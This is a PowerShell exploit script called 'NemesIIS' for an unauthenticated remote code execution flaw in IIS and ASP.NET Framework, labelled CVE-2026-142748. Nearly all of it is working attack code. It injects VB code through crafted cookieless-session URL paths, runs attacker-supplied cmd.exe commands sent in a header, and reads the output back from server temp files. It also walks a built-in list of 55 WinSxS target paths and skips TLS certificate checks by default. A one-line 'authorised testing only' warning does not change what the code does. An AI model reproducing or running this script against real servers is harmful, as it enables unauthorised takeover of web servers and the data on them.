[CmdletBinding()]
param(
    [Parameter(Position = 0)]
    [ValidateSet('exec')]
    [string]$Action = 'exec',

    [Parameter(Mandatory = $true)]
    [string]$Target,

    [string]$Cmd = 'whoami /all',

    [ValidateSet('universal', 'page', 'page-cookieless')]
    [string]$Technique = 'universal',

    [string]$Page,
    [string]$PagePath,
    [string[]]$Winsxs,
    [string]$WinsxsFile,
    [string]$BasePath = '/',
    [string]$Nonce,
    [int]$MaxSegment = 260,
    [int]$Dots = 8,
    [int]$TimeoutSec = 15,
    [string]$Proxy,
    [switch]$VerifyTls,
    [switch]$StopOnFirst,
    [int]$ReadRetries = 3,
    [double]$ReadDelay = 0.5,
    [string]$TmpDir
)

$ErrorActionPreference = 'Stop'
Set-StrictMode -Version Latest


$LS = [char]0x2028
$LQ = [char]0x201C
$RQ = [char]0x201D

$SCRIPT_VERSION = '1.9'
$RCE_PREFIX  = 'NEMESIIS-RCE:'
$END_MARKER  = 'NEMESIIS-END'
$OUT_FILE    = 'o'
$ERR_FILE    = 'e'
$CMD_HEADER  = 'X-C'
$TOKEN_HEADER = 'X-NT'

$WINSXS_PREFIX = 'Windows/WinSxS/'
$CACHE_FILE = Join-Path (Split-Path -Parent $PSCommandPath) '.nemesiis-cache'
$PATHINFO_PAD  = ('s' * 42)
$PATHINFO_QUERY = '?x'

$WINSXS_FALLBACK = @(
    'x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.17763.1_none_9bfbf6e7dd6e6ae1'
    'amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.17763.1_none_544ec010c8f241db'
    'x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.26100.1_none_841a5bd9f80e1060'
    'amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.26100.1_none_3c6d2502e391e75a'
    'x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515'
    'amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f'
    'x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4'
    'x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b'
    'amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe'
    'x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780'
    'amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_daf8cb919299ee7a'
    'x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8'
    'amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_a5d8238806c983c2'
    'x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22'
    'amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_b50de10ff887351c'
    'x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3'
    'amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a412720117039d'
    'x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_a0c3511bd585129a'
    'amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_59161a44c108e994'
    'x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.14393.0_none_96dbb48be4b4810e'
    'amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.14393.0_none_4f2e7db4d0385808'
    'x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_6.3.9600.16384_none_fae7ec4908907629'
    'x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08'
    'amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d724a3f25ca75'
    'x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.551_none_e43af837be6f8353'
    'x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb'
    'x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90'
    'x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f'
    'x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6'
    'amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_9c8db9a4a9f36602'
    'amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_145a37d52c8d6cc5'
    'amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_0d13972d879bc28a'
    'amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_6ce2ccfb28865649'
    'amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_1eac954140ba2ec0'
    'x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d'
    'x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_1d363a66af05244f'
    'x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672'
    'x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3'
    'amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_d9ea727b938d4397'
    'amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_d589038f9a88fb49'
    'amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_d12d0a73a17fad6c'
    'amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_d01e399fa2734fbd'
    'x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc'
    'x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_00dc74402cdc0819'
    'x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_fc7b055433d7bfcb'
    'x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_f81f0c383ace71ee'
    'x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_f7103b643bc2143f'
    'amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_ba3d967f176c89f6'
    'amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_b92f3d69185fdf13'
    'amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_b4cdce7d1f5b96c5'
    'amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_b071d561265248e8'
    'amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_af63048d2745eb39'
    'arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d71a83f25cbb9'
    'arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a411d0011704e1'
    'arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9ee803f27e02'
)

$SafeSet = New-Object 'System.Collections.Generic.HashSet[char]'
foreach ($ch in ('abcdefghijklmnopqrstuvwxyz' + 'ABCDEFGHIJKLMNOPQRSTUVWXYZ' + '0123456789' + "-._~!`$'()*+,;=:@&").ToCharArray()) {
    [void]$SafeSet.Add($ch)
}


function Write-Info { param([string]$Message = '') Write-Host "[*] $Message" -ForegroundColor Cyan }
function Write-Good { param([string]$Message = '') Write-Host "[+] $Message" -ForegroundColor Green }
function Write-Bad  { param([string]$Message = '') Write-Host "[-] $Message" -ForegroundColor Red }
function Write-Warn { param([string]$Message = '') Write-Host "[!] $Message" -ForegroundColor Yellow }

function Show-Banner {
    Write-Host '==============================================================' -ForegroundColor Cyan
    Write-Host '  NemesIIS - CVE-2026-142748 Exploit (PowerShell port)' -ForegroundColor Cyan
    Write-Host '  IIS + ASP.NET Framework unauthenticated RCE' -ForegroundColor Cyan
    Write-Host ('  build ' + $SCRIPT_VERSION + '  (exec, trace, 55 candidates)') -ForegroundColor DarkCyan
    Write-Host '==============================================================' -ForegroundColor Cyan
    Write-Warn 'Authorised testing only. Do not run against systems you do not own'
    Write-Warn 'or have written permission to test.'
    Write-Host ''
}


function Get-Pct {
    param([string]$Text)
    $sb = New-Object System.Text.StringBuilder
    foreach ($ch in $Text.ToCharArray()) {
        if ($SafeSet.Contains($ch)) {
            [void]$sb.Append($ch)
        }
        else {
            foreach ($b in [System.Text.Encoding]::UTF8.GetBytes([string]$ch)) {
                [void]$sb.Append(('%{0:X2}' -f $b))
            }
        }
    }
    return $sb.ToString()
}

function Assert-SegmentChars {
    param([string]$Segment)
    foreach ($bad in @('/', '?', '\', "`r", "`n", [char]0, [char]0x22)) {
        if ($Segment.Contains($bad)) { throw "payload contains forbidden character $([int][char]$bad)" }
    }
}

function Get-PayloadText {
    param(
        [ValidateSet('check', 'spawn', 'read', 'echo-c', 'exists')] [string]$Kind,
        [bool]$Colon = $true
    )

    $head = ''
    if ($Colon) { $head = ':' }
    $head = $head + $RQ + ',1)'

    switch ($Kind) {
        'echo-c' {
            $body = @(
                'Dim r=HttpContext.Current.Response',
                ('r.Write(' + $LQ + 'C|' + $RQ + ' & HttpContext.Current.Request.Headers(' + $LQ + $CMD_HEADER + $RQ + '))'),
                'r.End'
            )
        }
        'exists' {
            $body = @(
                'Dim r=HttpContext.Current.Response',
                'Dim t=System.IO.Path.GetTempPath',
                ('r.Write(' + $LQ + 'E|' + $RQ + ' & System.IO.File.Exists(t & ' + $LQ + $OUT_FILE + $RQ + ') & ' + $LQ + '|' + $RQ + ' & System.IO.File.Exists(t & ' + $LQ + $ERR_FILE + $RQ + '))'),
                'r.End'
            )
        }
        'check' {
            $body = @(
                'Dim r=HttpContext.Current.Response',
                ('r.Write(' + $LQ + $RCE_PREFIX + $RQ + ' & HttpContext.Current.Request.Headers(' + $LQ + $TOKEN_HEADER + $RQ + ') & ' + $LQ + ':' + $RQ + ' & System.Environment.MachineName)'),
                'r.End'
            )
        }
        'spawn' {
            $body = @(
                ('Diagnostics.Process.Start(New Diagnostics.ProcessStartInfo(' + $LQ + 'cmd' + $RQ + ',HttpContext.Current.Request.Headers(' + $LQ + $CMD_HEADER + $RQ + '))With{.UseShellExecute=False}).WaitForExit()')
            )
        }
        'read' {
            $body = @(
                'Dim r=HttpContext.Current.Response',
                'Dim t=System.IO.Path.GetTempPath',
                ('If System.IO.File.Exists(t&' + $LQ + $OUT_FILE + $RQ + ') Then r.WriteFile(t&' + $LQ + $OUT_FILE + $RQ + ') Else r.Write(' + $LQ + 'M:' + $RQ + '&t)'),
                'r.End'
            )
        }
    }

    $lines = @($head, '#If P=0', 'End Sub', 'Shared Sub New') + $body + @('End Sub', 'Sub R(__ctrl)', '#Const P=1', '#EndIf')
    return ($lines -join $LS)
}

function Format-Payload {
    param([string[]]$Body, [bool]$Colon = $true)
    $head = ''
    if ($Colon) { $head = ':' }
    $head = $head + $RQ + ',1)'
    $lines = @($head, '#If P=0', 'End Sub', 'Shared Sub New') + $Body + @('End Sub', 'Sub R(__ctrl)', '#Const P=1', '#EndIf')
    return ($lines -join $LS)
}

function Get-TempLine {
    param([string]$TempDir)
    if (-not $TempDir) { return 'Dim t=System.IO.Path.GetTempPath' }
    $parts = $TempDir.TrimEnd('\').Split('\')
    $exprs = @()
    for ($i = 0; $i -lt $parts.Count; $i++) {
        if ($i -gt 0) { $exprs += 'Chr(92)' }
        $exprs += ($LQ + $parts[$i] + $RQ)
    }
    $exprs += 'Chr(92)'
    return 'Dim t=' + ($exprs -join '&')
}

function Get-ReadBody {
    param([string]$TempDir, [bool]$Colon = $true, [switch]$Diagnostic)
    if (-not $TempDir) {
        if ($Diagnostic) {
            $body = @(
                'Dim r=HttpContext.Current.Response',
                'Dim t=System.IO.Path.GetTempPath',
                ('If System.IO.File.Exists(t&' + $LQ + $OUT_FILE + $RQ + ') Then r.WriteFile(t&' + $LQ + $OUT_FILE + $RQ + ') Else r.Write(' + $LQ + 'M:' + $RQ + '&t)'),
                'r.End'
            )
        }
        else {
            $body = @(
                'Dim r=HttpContext.Current.Response',
                'Dim t=System.IO.Path.GetTempPath',
                ('r.WriteFile(t & ' + $LQ + $OUT_FILE + $RQ + ')'),
                ('r.WriteFile(t & ' + $LQ + $ERR_FILE + $RQ + ')'),
                'r.End'
            )
        }
    }
    else {
        $tline = Get-TempLine -TempDir $TempDir
        if ($Diagnostic) {
            $body = @(
                'Dim r=HttpContext.Current.Response',
                $tline,
                ('If System.IO.File.Exists(t&' + $LQ + $OUT_FILE + $RQ + ') Then r.WriteFile(t&' + $LQ + $OUT_FILE + $RQ + ') Else r.Write(' + $LQ + 'M:' + $RQ + '&t)'),
                'r.End'
            )
        }
        else {
            $body = @(
                'Dim r=HttpContext.Current.Response',
                $tline,
                ('r.WriteFile(t & ' + $LQ + $OUT_FILE + $RQ + ')'),
                ('r.WriteFile(t & ' + $LQ + $ERR_FILE + $RQ + ')'),
                'r.End'
            )
        }
    }
    return Format-Payload -Body $body -Colon $Colon
}

function New-Segment {
    param([string]$Body, [string]$Nonce)
    $segment = $Body + $LS + "'" + $Nonce
    Assert-SegmentChars -Segment $segment
    return $segment
}


function Build-CookielessPath {
    param([string]$Base, [string]$Segment, [string]$Suffix, [int]$PathInfoDepth)
    if ($Segment.Length -gt $MaxSegment) {
        throw ("injected segment is {0} chars, over the {1} limit; http.sys UrlSegmentMaxLength returns 400 before IIS sees it" -f $Segment.Length, $MaxSegment)
    }
    $encoded = Get-Pct -Text $Segment
    return $Base.TrimEnd('/') + '/(X(A))/' + $encoded + $Suffix + '/' + $PATHINFO_PAD + '/..?' + ('\..' * $PathInfoDepth) + $PATHINFO_QUERY
}

function Build-PathUniversal {
    param([string]$TargetRel, [string]$Segment)
    $components = $TargetRel.Split('/')
    $depth = 1 + $Dots + $components.Count + 1
    $suffix = ('/...' * $Dots) + '/' + $TargetRel
    return Build-CookielessPath -Base $BasePath -Segment $Segment -Suffix $suffix -PathInfoDepth $depth
}

function Build-PathPageCookieless {
    param([string]$PageName, [string]$Segment)
    $parts = $PageName.Trim('/').Split('/')
    $depth = 1 + 1 + $parts.Count + 1
    $suffix = '/...' + '/' + ($parts -join '/')
    return Build-CookielessPath -Base $BasePath -Segment $Segment -Suffix $suffix -PathInfoDepth $depth
}

function Build-PathPage {
    param([string]$PageName, [string]$Segment)
    $raw = $Segment
    $pad = 250 - $raw.Length
    if ($pad -lt 0) { $pad = 0 }
    $segment = ('A' * $pad) + $raw
    if ($segment.Length -gt $MaxSegment) {
        throw ("injected segment is {0} chars, over the {1} limit" -f $segment.Length, $MaxSegment)
    }
    $encoded = Get-Pct -Text $segment
    return $BasePath.TrimEnd('/') + '/' + $encoded + '/..%20/' + $PageName.TrimStart('/')
}

function Get-Targets {
    if ($Technique -ne 'universal') { return @('') }
    if ($PagePath) { return @($PagePath) }

    $names = @()
    if ($Winsxs) { $names = @($Winsxs) }
    elseif ($WinsxsFile -and (Test-Path -LiteralPath $WinsxsFile)) { $names = @(Read-WinsxsFile -Path $WinsxsFile) }
    else {
        $default = Join-Path (Split-Path -Parent $PSCommandPath) 'winsxs.txt'
        if (Test-Path -LiteralPath $default) { $names = @(Read-WinsxsFile -Path $default) }
    }
    if (-not $names -or $names.Count -eq 0) { $names = $WINSXS_FALLBACK }

    if (Test-Path -LiteralPath $CACHE_FILE) {
        $cached = (Get-Content -LiteralPath $CACHE_FILE -ErrorAction SilentlyContinue | Select-Object -First 1)
        if ($cached) { $names = @($cached.Trim()) + @($names | Where-Object { $_ -ne $cached.Trim() }) }
    }

    $out = @()
    $seen = New-Object 'System.Collections.Generic.HashSet[string]'
    foreach ($n in $names) {
        $entry = $n.Replace('\', '/')
        if ($entry.StartsWith($WINSXS_PREFIX) -or $entry.Contains('/')) { $t = $entry }
        else { $t = $WINSXS_PREFIX + $entry + '/default.aspx' }
        if ($seen.Add($t)) { $out += $t }
    }
    return $out
}

function Read-WinsxsFile {
    param([string]$Path)
    $out = @()
    foreach ($raw in (Get-Content -LiteralPath $Path)) {
        $name = ($raw -split '#', 2)[0].Trim()
        if ($name) { $out += $name }
    }
    return $out
}


function Invoke-RawRequest {
    param(
        [string]$Path,
        [hashtable]$Headers
    )

    $uri = [System.Uri]$Target
    if ($uri.Scheme -notin @('http', 'https')) { throw 'target must be an http(s)://host[:port] URL' }
    $tls  = ($uri.Scheme -eq 'https')
    $hostName = $uri.Host
    $port = $uri.Port

    $lines = @(
        ('GET ' + $Path + ' HTTP/1.1'),
        ('Host: ' + $uri.Authority),
        'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)',
        'Accept: */*',
        'Accept-Encoding: identity',
        'Connection: close'
    )
    if ($Headers) {
        foreach ($k in $Headers.Keys) { $lines += ('{0}: {1}' -f $k, $Headers[$k]) }
    }
    $requestText = ($lines -join "`r`n") + "`r`n`r`n"
    $requestBytes = [System.Text.Encoding]::ASCII.GetBytes($requestText)

    $client = New-Object System.Net.Sockets.TcpClient
    if ($Proxy) {
        $pHost, $pPort = $Proxy.Split(':')[0], 8080
        if ($Proxy.Contains(':')) { $pPort = [int]$Proxy.Split(':')[1] }
        $ar = $client.BeginConnect($pHost, $pPort, $null, $null)
        if (-not $ar.AsyncWaitHandle.WaitOne($TimeoutSec * 1000)) { throw "connect to proxy $Proxy timed out" }
        $client.EndConnect($ar)
        $stream = $client.GetStream()

        if ($tls) {
            $connectReq = ("CONNECT {0}:{1} HTTP/1.1`r`nHost: {0}:{1}`r`n`r`n" -f $hostName, $port)
            $cb = [System.Text.Encoding]::ASCII.GetBytes($connectReq)
            $stream.Write($cb, 0, $cb.Length)
            $stream.Flush()
            $buf = New-Object byte[] 4096
            $seen = ''
            while (-not $seen.Contains("`r`n`r`n")) {
                $n = $stream.Read($buf, 0, $buf.Length)
                if ($n -le 0) { break }
                $seen += [System.Text.Encoding]::ASCII.GetString($buf, 0, $n)
            }
            if ($seen -notmatch '^HTTP/1\.[01] 200') { throw "proxy CONNECT failed: $($seen.Split([char]13)[0])" }
        }
    }
    else {
        $ar = $client.BeginConnect($hostName, $port, $null, $null)
        if (-not $ar.AsyncWaitHandle.WaitOne($TimeoutSec * 1000)) { throw "connect $hostName`:$port timed out" }
        $client.EndConnect($ar)
        $stream = $client.GetStream()
    }

    if ($tls) {
        if ($VerifyTls) {
            $callback = [System.Net.Security.RemoteCertificateValidationCallback] { param($s, $c, $ch, $e) return ($e -eq [System.Net.Security.SslPolicyErrors]::None) }
        }
        else {
            $callback = [System.Net.Security.RemoteCertificateValidationCallback] { param($s, $c, $ch, $e) return $true }
        }
        $ssl = New-Object System.Net.Security.SslStream($stream, $false, $callback)
        try {
        $ssl.AuthenticateAsClient($hostName, $null, [System.Security.Authentication.SslProtocols]::None, $false)
        }
        catch {
            throw "TLS handshake failed: $($_.Exception.Message)"
        }
        $stream = $ssl
    }

    $stream.WriteTimeout = $TimeoutSec * 1000
    $stream.ReadTimeout  = $TimeoutSec * 1000
    $stream.Write($requestBytes, 0, $requestBytes.Length)
    $stream.Flush()

    $ms = New-Object System.IO.MemoryStream
    $buf = New-Object byte[] 65536
    while ($true) {
        try { $n = $stream.Read($buf, 0, $buf.Length) }
        catch { break }
        if ($n -le 0) { break }
        $ms.Write($buf, 0, $n)
    }
    $raw = $ms.ToArray()
    $ms.Dispose()
    try { $stream.Dispose(); $client.Close() } catch { }

    if (-not $raw -or $raw.Length -eq 0) { throw 'no response (connection closed without data)' }
    return $raw
}

function Split-Response {
    param([byte[]]$Raw)
    $latin1 = [System.Text.Encoding]::GetEncoding(28591)
    $text = $latin1.GetString($Raw)
    $idx = $text.IndexOf("`r`n`r`n")
    if ($idx -lt 0) { return @{ Head = $text; Body = (New-Object byte[] 0) } }

    $head = $text.Substring(0, $idx)
    $bodyText = $text.Substring($idx + 4)

    if ($head.ToLower().Contains('transfer-encoding: chunked')) {
        $out = New-Object System.Text.StringBuilder
        $rest = $bodyText
        while ($rest.Length -gt 0) {
            $eol = $rest.IndexOf("`r`n")
            if ($eol -lt 0) { break }
            $sizeLine = $rest.Substring(0, $eol).Split(';')[0].Trim()
            $size = 0
            if (-not [int]::TryParse($sizeLine, [System.Globalization.NumberStyles]::HexNumber, $null, [ref]$size)) {
                $out = New-Object System.Text.StringBuilder $bodyText
                break
            }
            if ($size -eq 0) { break }
            $start = $eol + 2
            if ($start + $size -gt $rest.Length) { $size = $rest.Length - $start }
            [void]$out.Append($rest.Substring($start, $size))
            $rest = $rest.Substring([Math]::Min($start + $size + 2, $rest.Length))
        }
        $bodyText = $out.ToString()
    }
    return @{ Head = $head; Body = $latin1.GetBytes($bodyText) }
}

function ConvertFrom-ConsoleBytes {
    param([byte[]]$Bytes)
    if (-not $Bytes -or $Bytes.Length -eq 0) { return '' }
    foreach ($cp in @(65001, 936, 437, 1252)) {
        try {
            $enc = [System.Text.Encoding]::GetEncoding($cp, [System.Text.EncoderFallback]::ExceptionFallback, [System.Text.DecoderFallback]::ExceptionFallback)
            return $enc.GetString($Bytes)
        }
        catch { continue }
    }
    return [System.Text.Encoding]::GetEncoding(28591).GetString($Bytes)
}


function Send-Attempt {
    param([string]$TargetRel, [string]$AttemptNonce, [hashtable]$Headers, [string]$Body)

    $colon = ($Technique -ne 'page')
    $segment = New-Segment -Body $Body -Nonce $AttemptNonce

    switch ($Technique) {
        'page'            { $path = Build-PathPage -PageName $Page -Segment $segment }
        'page-cookieless' { $path = Build-PathPageCookieless -PageName $Page -Segment $segment }
        default           { $path = Build-PathUniversal -TargetRel $TargetRel -Segment $segment }
    }

    $raw = Invoke-RawRequest -Path $path -Headers $Headers
    $parsed = Split-Response -Raw $raw
    $status = '(no response)'
    if ($parsed.Head) { $status = $parsed.Head.Split("`r`n")[0] }

    if ($VerbosePreference -ne 'SilentlyContinue') {
        Write-Host '--- response head ---'
        Write-Host $parsed.Head
        Write-Host ('--- body ({0} bytes) ---' -f $parsed.Body.Length)
        if ($parsed.Body.Length -gt 0) {
            $slice = $parsed.Body[0..([Math]::Min(799, $parsed.Body.Length - 1))]
            Write-Host (ConvertFrom-ConsoleBytes -Bytes $slice)
        }
    }

    return @{ Status = $status; Body = $parsed.Body; Path = $path }
}

function Assert-SafeCmd {
    param([string]$Command)
    if ($Command.Contains("`r") -or $Command.Contains("`n")) {
        throw 'command contains a line break - refusing to send it in an HTTP header (header injection)'
    }
    foreach ($ch in $Command.ToCharArray()) {
        if ([int]$ch -gt 0x7F) {
            Write-Warn 'command contains non-ASCII characters. The request is ASCII-only, so they will be silently mangled to "?". Use: powershell -NoProfile -EncodedCommand <base64>'
            break
        }
    }
    $lower = $Command.ToLowerInvariant()
    if ($lower -match '\bping\b.*[-/]t\b') {
        Write-Warn 'ping with -t (or /t) never exits and will hang the exploit; use a finite count like "ping -n 1"'
    }
    if ($lower -match '^\s*pause\s*$') {
        Write-Warn 'pause waits for a keypress and will hang the exploit'
    }
    if ($lower -match '^\s*timeout\s*$') {
        Write-Warn 'timeout without /t waits for a keypress and will hang the exploit'
    }
}

function Get-CmdLine {
    param([string]$Command, [string]$TempDir)
    Assert-SafeCmd -Command $Command
    if ($TempDir) {
        $base = $TempDir.TrimEnd('\')
        $o = '"' + $base + '\' + $OUT_FILE + '"'
        $e = '"' + $base + '\' + $ERR_FILE + '"'
    }
    else {
        $o = '"%TEMP%\' + $OUT_FILE + '"'
        $e = '"%TEMP%\' + $ERR_FILE + '"'
    }
    $redirect = ' > ' + $o + ' 2> ' + $e
    return ('/c (' + $Command + ')' + $redirect + ' & echo ' + $END_MARKER + '>>' + $o)
}

function Invoke-ExecAttempt {
    param([string]$TargetRel, [string]$TempDir, [string]$SpawnBody, [bool]$Colon)

    $result = @{ Ok = $false; Stdout = ''; Stderr = ''; Status = ''; ReadStatus = ''; ReadBytes = 0; Preview = ''; NotCompiled = $false; NetError = $null }

    $cmdline  = Get-CmdLine -Command $Cmd -TempDir $TempDir
    $readBody = Get-ReadBody -TempDir $TempDir -Colon $Colon

    try {
        $res1 = Send-Attempt -TargetRel $TargetRel -AttemptNonce ([guid]::NewGuid().ToString('N').Substring(0, 8)) -Headers @{ $CMD_HEADER = $cmdline } -Body $SpawnBody
    }
    catch {
        $result.NetError = $_.Exception.Message
        return $result
    }

    $result.Status = $res1.Status
    if (-not ($res1.Status.Contains(' 200 ') -or $res1.Status.Contains(' 500 '))) {
        $result.NotCompiled = $true
        return $result
    }

    for ($i = 0; $i -lt $ReadRetries; $i++) {
        try {
            $res2 = Send-Attempt -TargetRel $TargetRel -AttemptNonce ([guid]::NewGuid().ToString('N').Substring(0, 8)) -Headers @{} -Body $readBody
        }
        catch {
            $result.NetError = $_.Exception.Message
            return $result
        }
        $readText = ConvertFrom-ConsoleBytes -Bytes $res2.Body
        $result.ReadStatus = $res2.Status
        $result.ReadBytes = $res2.Body.Length
        if (-not $result.Preview -and $result.ReadBytes -gt 0) {
            $result.Preview = ($readText -replace '\s+', ' ').Trim()
            if ($result.Preview.Length -gt 90) { $result.Preview = $result.Preview.Substring(0, 90) }
        }
        if ($readText.Contains($END_MARKER)) {
            $idx = $readText.IndexOf($END_MARKER)
            $result.Ok = $true
            $result.Stdout = $readText.Substring(0, $idx).TrimEnd("`r", "`n")
            $result.Stderr = $readText.Substring($idx + $END_MARKER.Length).Trim("`r", "`n")
            return $result
        }
        if (-not $res2.Status.Contains(' 200 ')) { break }
        Start-Sleep -Milliseconds ([int]($ReadDelay * 1000))
    }
    return $result
}

function Invoke-Exec {
    $colon = ($Technique -ne 'page')
    $spawnBody = Get-PayloadText -Kind 'spawn' -Colon $colon
    $targets   = @(Get-Targets)

    if ($TmpDir) {
        $tempDirs = @($TmpDir)
    }
    else {
        $tempDirs = @($null, 'C:\Windows\Temp', 'C:\inetpub\temp', 'C:\inetpub\temp\appPools', 'C:\Users\Public', 'C:\ProgramData')
    }

    Write-Info ("target  : {0}" -f $Target)
    Write-Info ("command : {0}" -f $Cmd)
    $tdLabel = ($tempDirs | ForEach-Object { if ($_) { $_ } else { '%TEMP%' } }) -join ', '
    Write-Info ("temp dirs: {0}" -f $tdLabel)

    $viable = 0
    $lastStatus = ''
    $diagShown = $false
    $trace = @()

    foreach ($rel in $targets) {
        $relCompiled = $false

        foreach ($td in $tempDirs) {
            $r = Invoke-ExecAttempt -TargetRel $rel -TempDir $td -SpawnBody $spawnBody -Colon $colon

            if ($r.Ok) {
                if ($r.Stdout) { [Console]::Out.WriteLine($r.Stdout) }
                if ($r.Stderr) { [Console]::Error.WriteLine($r.Stderr) }
                if ($td) { Write-Info ("output read from {0}" -f $td) }
                return 0
            }
            if ($r.NetError) { $lastStatus = $r.NetError; continue }
            if ($r.NotCompiled) { $lastStatus = $r.Status; continue }

            $relCompiled = $true
            $lastStatus = $r.Status
            $viable++
            try {
                $leaf = ($rel -split '/')[2]
                if ($leaf) { Set-Content -LiteralPath $CACHE_FILE -Value $leaf -Encoding ASCII -ErrorAction SilentlyContinue }
            }
            catch { }

            $short = $rel
            $parts = $rel.Split('/')
            if ($parts.Count -ge 3) { $short = $parts[2] }
            $tdName = if ($td) { $td } else { '%TEMP%' }
            $trace += ('{0}  tmp={1}  spawn={2}  read={3} ({4}B) {5}' -f $short, $tdName, $r.Status, $r.ReadStatus, $r.ReadBytes, $r.Preview)
        }

        if (-not $diagShown -and $relCompiled) {
            $diagShown = $true
            try {
                $res3 = Send-Attempt -TargetRel $rel -AttemptNonce ([guid]::NewGuid().ToString('N').Substring(0, 8)) -Headers @{} -Body (Get-ReadBody -TempDir $TmpDir -Colon $colon -Diagnostic)
                $dt = (ConvertFrom-ConsoleBytes -Bytes $res3.Body).Trim()
                if ($dt.StartsWith('M:')) {
                    $realTemp = $dt.Substring(2)
                    if ($realTemp -and ($tempDirs -notcontains $realTemp)) {
                        Write-Warn ("no output via configured dirs; retrying with worker temp path: " + $realTemp)
                        $r = Invoke-ExecAttempt -TargetRel $rel -TempDir $realTemp -SpawnBody $spawnBody -Colon $colon
                        if ($r.Ok) {
                            if ($r.Stdout) { [Console]::Out.WriteLine($r.Stdout) }
                            if ($r.Stderr) { [Console]::Error.WriteLine($r.Stderr) }
                            return 0
                        }
                        $lastStatus = $r.Status
                    }
                }
            }
            catch { Write-Warn ('diagnostic read failed: ' + $_.Exception.Message) }
        }

        if ($StopOnFirst) { break }
    }

    if ($viable -eq 0) {
        Write-Bad ("{0} candidates never reached compilation (last status: {1})" -f $targets.Count, $(if ($lastStatus) { $lastStatus } else { '(no response)' }))
        if ($lastStatus -match '404') {
            Write-Bad 'No WinSxS page matched. Enumerate locally: dir /ad /b C:\Windows\WinSxS | findstr aspnet_webadmin'
            Write-Bad 'then put the name in winsxs.txt next to this script.'
        }
        return 1
    }

    Write-Bad ("compiled, but no output came back (spawn={0})" -f $lastStatus)
    if ($trace.Count -gt 0) {
        foreach ($row in ($trace | Select-Object -First 12)) { Write-Bad ('  ' + $row) }
    }
    return 1
}


Show-Banner

